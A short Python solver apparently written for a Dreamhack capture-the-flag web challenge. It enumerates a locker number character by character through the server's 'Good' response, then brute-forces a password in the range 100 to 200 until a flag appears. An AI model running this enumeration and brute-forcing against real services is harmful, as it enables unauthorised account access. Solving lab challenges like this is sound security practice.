import requests
import string
import re

URL = 'http://host3.dreamhack.games:9377'

alphanumeric = string.ascii_lowercase + string.digits

found = ''

for i in range(4):
    for locker in alphanumeric:
        test = found + locker
        print(test)
        r = requests.post(URL, data={'locker_num': f'{test}'})
        res = re.findall(r'<pre>(.*?)</pre>', r.text)
        if res[0] == 'Good':
            found += f'{locker}'
            break
            
print(found)

for passwd in range(100, 201):
    print(passwd)
    r = requests.post(URL, data={'locker_num': f'{found}', 'password': f'{passwd}'})
    res = re.findall(r'<pre>(.*?)</pre>', r.text)
    if 'FLAG' in res[0]:
        print(res[0])
        break